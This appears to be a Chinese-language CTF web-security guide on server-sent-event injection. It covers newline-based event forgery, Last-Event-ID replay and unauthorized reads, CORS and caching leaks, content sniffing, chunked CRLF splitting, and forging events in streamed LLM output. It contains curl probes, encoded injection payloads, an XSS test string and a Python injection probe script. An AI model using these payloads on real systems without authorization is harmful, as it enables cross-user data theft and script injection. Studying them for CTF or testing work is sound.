---
title: CTF Web - 流式响应注入（SSE 事件伪造与 chunked 拆分）
categories: ["web"]
topics:
  - text/event-stream 的 data/event/id/retry 语义与 \n\n 分帧
  - 换行注入造成的事件伪造
  - Last-Event-ID 重放与越权
  - 反向代理缓冲导致的「看起来没流」误判
  - chunked 流里的 CRLF 与响应拆分
  - Content-Type 嗅探与事件缓存
signals:
  - "Content-Type: text/event-stream"
  - "data: / event: / id: / retry:"
  - "Last-Event-ID"
  - "EventSource / withCredentials"
  - "X-Accel-Buffering / proxy_buffering"
  - "Transfer-Encoding: chunked"
load_when: 目标存在 SSE/长连接接口、聊天或进度推送、流式 LLM 输出，用户输入会回显进事件流，或需要判断「没在流」是真没流还是代理缓冲时加载。
---
# 流式响应注入：SSE 事件伪造与 chunked 拆分

> **适用版本**: WHATWG HTML（SSE 现行标准）、Chrome 120+/Firefox 121+（EventSource）、nginx 1.24（`proxy_buffering`/`X-Accel-Buffering`）、Node 20（`res.write`）、Python 3.11（Starlette `StreamingResponse`）
> **最后更新**: 2026-12-06
> **覆盖**: SSE 分帧规则、换行注入与事件伪造、`Last-Event-ID` 重放越权、CORS 与 `withCredentials`、代理缓冲与缓存、chunked 流 CRLF 拆分、`text/event-stream` 被当 HTML 解析
> **参考**: 见文末「参考来源」

**目录**：[识别与 Triage](#识别与-triage) · [核心知识点](#核心知识点) · [攻击链与解题流程](#攻击链与解题流程) · [常见变体与绕过](#常见变体与绕过) · [工具与脚本模板](#工具与脚本模板) · [易错点与验证](#易错点与验证) · [进阶方向](#进阶方向) · [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 响应头 `Content-Type: text/event-stream`，body 形如 `data: {...}\n\n`，且 `curl` 加 `-N` 才看得到增量输出。
- 有 `/stream`、`/events`、`/sse`、`/api/chat` 这类长连接端点，前端用 `new EventSource(url)`。
- 用户输入（昵称、消息、进度文本、报告内容）会出现在 `data:` 后面——**这就是注入点**。
- 抓包里出现 `Last-Event-ID` 请求头，说明服务端按事件 ID 做断点续传。
- 反向代理是 nginx/CloudFront，响应一次性到齐（不是逐条）——先排代理缓冲，别急着下「没流」的结论。
- 响应缺 `Cache-Control: no-store`，而 body 里有用户私有内容——缓存泄露候选。

### 5 分钟检查清单

```bash
T=http://target/api/stream
# 1) 看是不是真流：-N 关缓冲，观察到达时间
curl -sS -N -D- "$T" --max-time 6 | head -40
# 2) 看增量：分两次采样，比较字节数是否增长
curl -sS -N "$T" --max-time 3 | wc -c; curl -sS -N "$T" --max-time 6 | wc -c
# 3) 看关键头：缓存/缓冲/嗅探
curl -sS -N -o /dev/null -D- "$T" --max-time 3 | grep -iE 'content-type|cache-control|x-accel|x-content-type|transfer-encoding'
# 4) 试换行注入：把 \n 塞进回显字段
curl -sS -N "$T?msg=hi%0A%0Aevent%3A%20admin%0Adata%3A%20pwn" --max-time 5
# 5) 试 Last-Event-ID 越权
curl -sS -N "$T" -H 'Last-Event-ID: 1' --max-time 3; curl -sS -N "$T" -H 'Last-Event-ID: 999999' --max-time 3
# 6) 跨域与凭据
curl -sS -o /dev/null -D- -H 'Origin: https://evil.example' "$T" -m 3 | grep -i 'access-control'
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| `curl` 一次性打印全部，浏览器却是增量 | 代理缓冲（`proxy_buffering on`）或中间层 gzip |
| body 里 `data:` 后出现攻击者写的 `event:` | 输入未过滤换行，事件伪造可行 |
| 改 `Last-Event-ID` 拿到别人的事件 | 续传未做归属校验（越权） |
| `Cache-Control` 缺失且含私数据 | 代理/浏览器缓存，可能跨用户泄露 |
| `X-Content-Type-Options` 缺失 | 可能被当 HTML 解析，事件内容成脚本 |
| 响应头有 `Content-Length` 却声明 event-stream | 不是真流，是「一次性伪流」 |
| 500 后连接立刻断开、浏览器狂重连 | `retry:` 太短，可作 DoS 放大器 |

## 核心知识点

### 协议：字段语义与分帧

```
data: 第一行
data: 第二行        <- 多行 data 用 \n 拼接后一起派发
event: update       <- 事件类型，缺省为 message
id: 42              <- 更新 last event ID，重连时放进 Last-Event-ID 请求头
retry: 3000         <- 重连间隔（毫秒，仅数字）
: keep-alive        <- 冒号开头是注释，不派发
                    <- 空行（\n\n）才真正派发一次事件
```

关键细节：

- **只有空行触发派发**；没有空行，前面的 `data:` 一直累积。
- 字段名后的**第一个空格被剥离**，因此 `data:{"a":1}` 与 `data: {"a":1}` 等价。
- `event` 值会进事件的 `type`；`EventSource` 上只能通过 `addEventListener(type)` 收到，`onmessage` 只收 `message`。
- `data` 缓冲为空时**不派发**（只发 `event:` 不给 `data:` 什么都不会发生）。
- `id` 中若含 NULL（U+0000）会被忽略；`retry` 非纯数字则忽略。
- 编码固定 UTF-8，可带 BOM。

### 事件伪造：换行就是分隔符

若服务端把用户输入直接拼进 `data:`（聊天消息、任务名、文件名、LLM 回显），一个换行就能「关掉」当前事件并新开一个：

```text
后端本意:  data: hi\n\n            （一条无害消息）
攻击输入:  hi\n\nevent: admin\ndata: {"role":"admin"}\n\n
最终线上:  data: hi
                              <- 空行，上一事件派发
           event: admin
           data: {"role":"admin"}
                              <- 又派发一个 attacker 定义的事件
```

危害取决于前端信任度：若前端把事件当「服务端权威数据」渲染（如 `renderEvent(JSON.parse(e.data))`、或 `event: redirect` 直接改 `location`），就是**前端逻辑注入/存储型 DOM XSS**；若同一流还被别的用户消费（广播房间），则可污染他人视图。

**判定要点**：注入必须能进入 `data:`/`event:`/`id:` 的行首位置；仅 `\r`、`\r\n`、`\n` 都是行分隔（规范按 `\r\n`、`\r`、`\n` 三者切行）。

### `Last-Event-ID` 重放与越权

- 浏览器重连时自动带 `Last-Event-ID: <最后一个 id>`；服务端常用它「从该 id 之后继续推」。
- 若服务端**只用 id 定位缓存位置、不校验该事件属于当前用户**，改 id 即可读到别人的事件（越权读）；改小 id 可重放已消费事件（重放攻击，如重复触发「支付成功」）。
- 若 id 是自增序号或时间戳，枚举成本极低：「`Last-Event-ID: 1` → 全量重放」是经典打法。
- 修法层面（写报告用）：服务端应把 id 与用户会话绑定校验，或改用不可猜测的、带签名的游标。

### `EventSource` 的跨域与 `withCredentials`

- `new EventSource(url)` 默认**不带凭据**；`new EventSource(url, { withCredentials: true })` 才发 Cookie。
- 跨域必须服务端给 `Access-Control-Allow-Origin`；带凭据时**不能用 `*`**，必须回显具体 Origin，且配 `Access-Control-Allow-Credentials: true`。
- 常见缺陷：接口回 `Access-Control-Allow-Origin: *` + `Access-Control-Allow-Credentials: true`（浏览器直接拒绝），或**回显任意 Origin 且带凭据**（等价于全开放，任意站点可读受害者的私有事件流）。
- 缺 `Vary: Origin` 且中间有缓存时，一个 Origin 的 CORS 响应会被缓存后发给另一个 Origin（缓存投毒型 CORS 绕过，详见 `knowledge\web-cache-poisoning.md`）。

### 反向代理缓冲：为什么「看起来没流」

- nginx 默认 `proxy_buffering on`：上游的流会先被攒进缓冲区，客户端看到「卡住 → 一次性喷出」。
- `X-Accel-Buffering: no` 响应头可让 nginx 对该响应关缓冲；等价做法是 `proxy_buffering off`（全局/ location 级）。
- 还有几层会「伪流」：`gzip on`（压缩缓冲）、CDN 的响应缓冲、`proxy_cache`、应用侧框架缓冲（如某些 WSGI 中间件）。
- **判定顺序**：先 `curl -N` 直连（绕过 CDN，用 IP+Host），再经代理对比；两侧行为不同即锁定缓冲层。

### 缓存：缺 `no-store` 的事件缓存

- `text/event-stream` 响应若没有 `Cache-Control: no-store`，且 URL 可被他人复用（无 per-user token），代理/浏览器可能缓存事件体并在后续请求中回放。
- 更糟的是「缓存键 = URL」而内容 = 用户 A 的私有流：B 请求同 URL 直接拿到 A 的事件。
- 验证：`curl -D-` 看 `Cache-Control`、`Age`、`X-Cache`；用两个不同会话请求同一 URL 比对 body。

### chunked 流里的 CRLF 与响应拆分

- 流式响应通常用 `Transfer-Encoding: chunked`，没有 `Content-Length`；一旦**应用把未过滤的用户输入写进响应头**（或写进 `Location`/`Set-Cookie` 之类），`\r\n` 就能插入新头（响应拆分），在流式场景里同样成立。
- 与普通响应拆分的差别：流式输出分多个 chunk，攻击者只需控制某一次 `write` 的内容即可，无需整包构造。
- 头注入的基础与判别见 `knowledge\web-crlf-injection.md`；本文只讲它在流式响应中的落点。

### `Content-Type` 嗅探：event-stream 被当 HTML

- 若响应缺 `X-Content-Type-Options: nosniff`，某些场景（尤其被 `file:`/下载/`iframe` 加载）浏览器可能按内容嗅探成 HTML——`data:` 后面可控内容即可变成 `<script>`。
- 需要 `data:` 里出现完整标签且被当作 HTML 解析器消费（例如后端把流内容同时写进 HTML 报告、或浏览器把 `text/event-stream` 降级显示）。
- 验证：`curl -D-` 看有无 `nosniff`；把 `data: <img src=x onerror=alert(1)>` 塞进去，用浏览器直接访问该 URL（而非 EventSource）看是否执行。

### 流式 LLM 输出把用户输入回显进事件

- 流式对话最常见形态：`data: {"delta":"..."}` 逐 token 推送；若同一 SSE 流里还带「工具调用结果」「系统提示摘要」，而用户输入未转义就被拼进去，就能伪造事件或抢先闭合 JSON。
- 具体到 AI 应用层的注入（提示注入、工具结果污染）见 `knowledge\ai-security-prompt-injection.md`，本文只讲「流层」的伪造与拆分。

## 攻击链与解题流程

### Step 1 确认是真流还是被缓冲

**目的**：排除代理/压缩造成的假象，拿到真实的增量行为。

**命令**：

```bash
T=http://target/api/stream
curl -sS -N -D- "$T" --max-time 8 | head -60
# 直连后端（绕过 CDN）：用解析到的源站 IP + Host
curl -sS -N -D- -H 'Host: target.example' http://10.0.0.7/api/stream --max-time 8 | head -60
```

**失败分支**：
- 两侧都一次性返回——应用侧就是伪流（框架缓冲），改为测协议语义而非流行为。
- 直连也拿不到——需要先过认证，回到登录拿 Cookie 再测。

### Step 2 定位回显点：哪个字段进了 `data:`

**目的**：找到「用户可控 → 事件体」的拼接点。

**命令**：

```bash
# 唯一标记法：每个可控字段塞一个标记，看哪个出现在事件里
for p in msg name title file q; do
  printf '%-6s ' "$p"
  curl -sS -N "http://target/api/stream?$p=MARK-$p" --max-time 3 | grep -c "MARK-$p"
done
```

**失败分支**：
- 全为 0——该端点不回显输入；换写接口（发消息 → 广播流），或去看 LLM 端点的 `messages[].content`。
- 回显但被转义成 `\n` 字面量——说明做了 JSON 序列化（安全），转 Step 3 的 `id`/`event` 通道。

### Step 3 换行注入：伪造一个 `event:`

**目的**：验证「换行能否闭合当前事件并新开一个」。

**命令**：

```bash
python3 - <<'PY'
import urllib.parse as u
payload = "hi\n\nevent: admin\ndata: {\"role\":\"admin\"}\n\n"
print("http://target/api/stream?msg=" + u.quote(payload))
PY
curl -sS -N "http://target/api/stream?msg=hi%0A%0Aevent%3A%20admin%0Adata%3A%20%7B%22role%22%3A%22admin%22%7D%0A%0A" --max-time 5
# 只注入 \r 与 \r\n 各试一次（三者都是行分隔）
curl -sS -N "http://target/api/stream?msg=x%0Devent%3Aadmin%0Ddata%3A1%0D%0D" --max-time 5
```

**失败分支**：
- 输出里 `\n` 变成 `\\n`——已被 JSON/JS 字符串转义，事件伪造不成立；转 `id:` 与 `event:` 字段（有些实现只转义 `data`）。
- 事件体根本没生成——需要先让服务端「推一条消息」（POST 到发消息接口，再读流）。

### Step 4 `Last-Event-ID` 越权与重放

**目的**：用别人的 id 读别人事件，或用旧 id 重放。

**命令**：

```bash
for id in 0 1 2 42 999999 -1; do
  printf '%-8s ' "$id"
  curl -sS -N "http://target/api/stream" -H "Last-Event-ID: $id" --max-time 3 | head -3 | tr '\n' '|'
  echo
done
```

**失败分支**：
- 全部空/全 400——服务端不认外部 id，或校验了归属；转 Step 5 的缓存与 CORS。
- 返回的是自己的事件——说明 id 空间全局自增，可尝试相邻 id 枚举他人。

### Step 5 缓存、嗅探与 CORS 三连

**目的**：把「事件可见」升级为「跨用户泄露」或「脚本执行」。

**命令**：

```bash
curl -sS -N -o /dev/null -D- "http://target/api/stream" -m 3 | grep -iE 'cache-control|age|x-cache|nosniff|access-control'
# 带凭据的 CORS 检查
curl -sS -N -o /dev/null -D- -H 'Origin: https://evil.example' "http://target/api/stream" -m 3 | grep -i 'access-control'
# 缓存回放：同一 URL 二次请求，看 Age/ETag 是否命中
curl -sS -N -o /dev/null -D- "http://target/api/stream" -m 3 | grep -iE '^age|x-cache|etag'
```

**失败分支**：
- 有 `no-store` 且 `nosniff` 齐全、CORS 严格——该端点无这三类问题，报告只写事件伪造与协议语义。
- CORS 回 `*` 且不允许凭据——浏览器不带凭据仍可读公开流，只算信息暴露。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| 换行注入伪造事件 | 输入未转义进 `data:` | `\n\n` 闭合 + 自定 `event:`/`data:` |
| `\r` / `\r\n` 变体 | 只过滤了 `\n` | 规范三种行分隔都算 |
| 只污染 `event:` 字段 | 实现只转义 data | 自定义事件类型触发前端特权逻辑 |
| 代理缓冲伪流 | `proxy_buffering on`、gzip | 误判「没在流」，需直连对比 |
| 缺 `no-store` 缓存泄露 | 内容随用户变、URL 不变 | 代理/浏览器回放他人事件 |
| `text/event-stream` 当 HTML | 缺 `nosniff` | `data:` 里的标签被执行 |
| chunked 头注入 | 用户输入进响应头 | 单次 `write` 即可插入 `\r\n` |
| `retry:` 极小值 | 服务端可控 retry | 客户端重连风暴，DoSnow |
| CORS 回显任意 Origin | `*` + credentials 或反射 Origin | 任意站点读私有流 |

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| curl | 8.4+ | `-N` 关缓冲，`-D-` 抓头，`--max-time` 止损 | 不加 `-N` 会误判「一次性」 |
| python3 | 3.11+ | 构造换行 payload、解析事件流 | 用 `urllib.parse.quote` 精确保留分隔符 |
| Chrome DevTools | 120+ | Network → EventStream 面板看真实分帧 | 比 `curl` 直观，能看到 `id`/`event` |
| Burp Repeater | 2024+ | 手工改 `%0A`/`%0D`、并发读同一流 | 关掉「自动修正换行」 |
| mitmproxy | 10+ | 脚本化改写 SSE 帧、模拟断线重连 | 便于测 `Last-Event-ID` 流程 |

### 脚本 1：SSE 帧解析与注入探测

```python
#!/usr/bin/env python3
# sse_probe.py <url> [param] —— 按规范分帧统计事件，并尝试换行注入
import sys, time, urllib.parse, urllib.request
URL = sys.argv[1]; PARAM = sys.argv[2] if len(sys.argv) > 2 else "msg"
INJ = "hi\n\nevent: admin\ndata: {\"pwned\":true}\n\n"
def stream(url, timeout=6):
    req = urllib.request.Request(url, headers={"Accept": "text/event-stream"})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        for chunk in iter(lambda: r.readline(), b""):
            yield chunk.decode("utf-8", "replace")
def frames(lines):
    buf = {"event": "message", "data": "", "id": None}
    for ln in lines:
        ln = ln.rstrip("\r\n")
        if ln == "":
            if buf["data"] != "": yield dict(buf)
            buf = {"event": "message", "data": "", "id": None}; continue
        if ln.startswith(":"): continue
        k, _, v = ln.partition(":"); v = v[1:] if v.startswith(" ") else v
        if k == "data": buf["data"] += v + "\n"
        elif k in ("event", "id"): buf[k] = v
for f in frames(stream(URL + "?" + urllib.parse.urlencode({PARAM: INJ}))):
    print(f"[evt] type={f['event']:8s} id={f['id']} data={f['data'][:80]!r}")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 不加 `-N` 就断言「没流」 | curl 一次性打印 | 加 `-N`；再用 DevTools EventStream 面板对照 |
| 认为必须 `\n\n` 才能伪造 | 只试 `\n\n` 失败就放弃 | 试 `\r`、`\r\n`、单独 `\n` |
| 在 JSON 里塞 `\n` 测注入 | 后端 `json.dumps` 转义为 `\\n` | 先确认拼接是字符串而非 JSON 序列化后的再拼接 |
| 用 GET 长度受限 | 长 payload 被 414 | 改用 POST 触发的事件源，或缩短到关键分隔符 |
| 误判 `Last-Event-ID` 生效 | 服务端其实忽略了该头 | 对比「带/不带该头」的响应起始位置 |
| 把浏览器自动重连当攻击 | 只是 `retry:` 默认值 | 看 `retry:` 字段与 Network 时间轴 |
| 忽略 gzip 造成的伪流 | 头部有 `content-encoding: gzip` | `curl --compressed` 与不加对比 |
| 只测一个用户会话 | 缓存/CORS 缺陷需要跨会话 | 两个 cookie jar 请求同一 URL 比对 |
| 把事件伪造当 XSS 直接下结论 | 前端其实只 `JSON.parse` 后取字段 | 看前端消费代码，确认是否有 `innerHTML`/`location` 赋值 |

## 进阶方向

1. **流式协议矩阵**：同一路径测 SSE / `multipart/x-mixed-replace` / 裸 chunked / WebSocket 升级，找「同类数据、不同转义强度」的落差。
2. **断线重连语义攻击**：构造网络中断（mitmproxy 切断），观察服务端是否重放、是否双发、是否信任客户端 `Last-Event-ID`。
3. **缓存键与 Vary 组合**：把 `Origin`/`Accept`/cookie 与 CDN 缓存键做排列，找「A 的流被缓存给 B」。
4. **前端消费侧审计**：把每个 `addEventListener(type)` 与其 DOM 操作列出来，判断伪造哪个 `event:` 最有杀伤力。
5. **流式 JSON 抢先闭合**：LLM 流里 `data:` 是增量 JSON 片段时，尝试插入 `"}`/`],"admin":true,` 让前端拼出额外字段。

## 参考来源

- WHATWG HTML：Server-sent events（字段语义、分帧、`Last-Event-ID`、重连算法）— https://html.spec.whatwg.org/multipage/server-sent-events.html（访问于 2026-12-06）
- MDN：`EventSource`（`withCredentials`、事件类型、自动重连）— https://developer.mozilla.org/en-US/docs/Web/API/EventSource（访问于 2026-12-06）
- MDN：`Cache-Control`（`no-store`/`no-cache` 语义）— https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Cache-Control（访问于 2026-12-06）
- MDN：`X-Content-Type-Options`（`nosniff` 与嗅探行为）— https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/X-Content-Type-Options（访问于 2026-12-06）
- MDN：跨源资源共享 CORS（凭据与 `*` 的互斥规则）— https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS（访问于 2026-12-06）
- nginx `ngx_http_proxy_module`（`proxy_buffering`、`X-Accel-Buffering`、`proxy_ignore_headers`）— https://nginx.org/en/docs/http/ngx_http_proxy_module.html（访问于 2026-12-06）
- RFC 9112：HTTP/1.1 传输层（第 7 章 chunked 编码与分块边界）— https://www.rfc-editor.org/rfc/rfc9112.html（访问于 2026-12-06）
- OWASP：HTTP Response Splitting（CRLF 进响应的经典成因）— https://owasp.org/www-community/attacks/HTTP_Response_Splitting（访问于 2026-12-06）

<!-- 边界：CRLF 基础见 web-crlf-injection.md；缓存投毒见 web-cache-poisoning.md；AI 提示注入见 ai-security-prompt-injection.md。 -->
